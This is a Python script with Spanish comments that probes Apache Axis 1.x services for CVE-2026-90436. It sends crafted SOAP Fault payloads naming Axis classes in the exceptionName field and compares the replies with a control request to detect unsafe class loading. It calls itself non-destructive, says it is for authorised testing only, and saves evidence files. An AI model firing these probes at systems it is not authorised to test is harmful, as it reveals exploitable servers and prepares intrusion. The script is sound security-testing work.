#!/usr/bin/env python3
"""Comprobacion NO destructiva de CVE-2026-90436 (Apache Axis 1.x). Solo con autorizacion.

Un Axis vulnerable carga cualquier clase indicada en <exceptionName> y busca en ella un
constructor(String). Aqui se nombran clases del propio Axis que no tienen ese constructor
y que dependen de librerias opcionales (JMS, JavaMail, Castor, HttpClient). Si faltan, la busqueda falla con
NoClassDefFoundError. No se ejecuta ningun constructor ni comando.

  python3 cve_2026_90436_check.py https://TARGET/01disd/services/Version [--proxy http://127.0.0.1:8080]
"""
import argparse, html, re, ssl, sys, time
import urllib.error, urllib.request
from pathlib import Path
from urllib.parse import urlsplit

CONTROL = "no.existe.ClaseDeControl"
PROBES = {"org.apache.axis.transport.jms.SimpleJMSWorker": "javax/jms/",
          "org.apache.axis.transport.mail.MailWorker": "javax/mail/",
          "org.apache.axis.encoding.ser.castor.CastorDeserializer": "org/exolab/castor/",
          "org.apache.axis.transport.http.CommonsHTTPSender": "org/apache/commons/httpclient/"}
BODY = '''<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
  xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soapenv:Body>
    <soapenv:Fault>
      <faultcode>x</faultcode>
      <faultstring>x</faultstring>
      <detail>
        <data xsi:type="xsd:string">comprobacion</data>
        <exceptionName>%s</exceptionName>
      </detail>
    </soapenv:Fault>
  </soapenv:Body>
</soapenv:Envelope>'''


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="URL de un servicio Axis, p. ej. https://host/01disd/services/Version")
    ap.add_argument("--proxy", help="proxy HTTP, p. ej. http://127.0.0.1:8080 (Burp)")
    ap.add_argument("--cookie")
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--out", help="carpeta de evidencias")
    a = ap.parse_args()
    if urlsplit(a.url).scheme not in ("http", "https"):
        sys.exit("La URL debe empezar por http:// o https://")
    out = Path(a.out or f"evidencias_90436_{urlsplit(a.url).hostname}_{time.strftime('%Y%m%d_%H%M%S')}")
    out.mkdir(parents=True, exist_ok=True)
    opener = urllib.request.build_opener(
        NoRedirect, urllib.request.HTTPSHandler(context=ssl._create_unverified_context()),
        urllib.request.ProxyHandler({"http": a.proxy, "https": a.proxy} if a.proxy else {}))

    def send(name, cls):
        headers = {"Content-Type": "text/xml;charset=UTF-8", "SOAPAction": '""', "User-Agent": "axis-check"}
        if a.cookie:
            headers["Cookie"] = a.cookie
        body = BODY % cls
        try:
            try:
                r = opener.open(urllib.request.Request(a.url, body.encode(), headers), timeout=a.timeout)
            except urllib.error.HTTPError as e:
                r = e
            with r:
                code, loc, text = r.status, r.headers.get("Location"), r.read(1_000_000).decode("utf-8", "replace")
        except OSError as e:
            sys.exit(f"Sin conexion: {e}")
        (out / f"{name}.txt").write_text(f"POST {a.url}\nSOAPAction: \"\"\n\n{body}\n\n== RESPUESTA {code} ==\n{text}",
                                         encoding="utf-8")
        if 300 <= code < 400:
            sys.exit(f"Redirige a {loc}: lanza el script con esa URL si esta en alcance")
        m = re.search(r"<faultstring[^>]*>(.*?)</faultstring>", text, re.S)
        msg = " ".join(html.unescape(m.group(1)).split()) if m else ""
        print(f"[{code}] {cls}\n      {msg[:160] or '(sin faultstring)'}")
        return code, msg, text

    base = send("0_control", CONTROL)
    res = {c: send(f"{i}_{c.rsplit('.', 1)[1]}", c) for i, c in enumerate(PROBES, 1)}
    hits = [c for c, dep in PROBES.items()
            if "NoClassDefFoundError" in res[c][2] and dep in res[c][2]
            and "NoClassDefFoundError" not in base[2]]
    if hits:
        v = "VULNERABLE: Axis proceso la clase indicada en la peticion. No demuestra RCE, que requiere un gadget"
    elif "<faultstring" not in base[2]:
        v = "NO CONCLUYENTE: la respuesta de control no es un SOAP Fault de Axis (WAF, login o ruta incorrecta)"
    elif any((r[0], r[1]) != (base[0], base[1]) for r in res.values()):
        v = "INDICIO: las respuestas difieren del control, pero sin el error esperado. Revisa las evidencias"
    else:
        v = "NO CONCLUYENTE: sin diferencias. Puede estar parcheado, tener todas esas librerias o filtrar la peticion"
    print(f"\n{v}\nEvidencias: {out.resolve()}")
    (out / "resumen.txt").write_text(f"{a.url}\n{v}\n", encoding="utf-8")


if __name__ == "__main__":
    main()
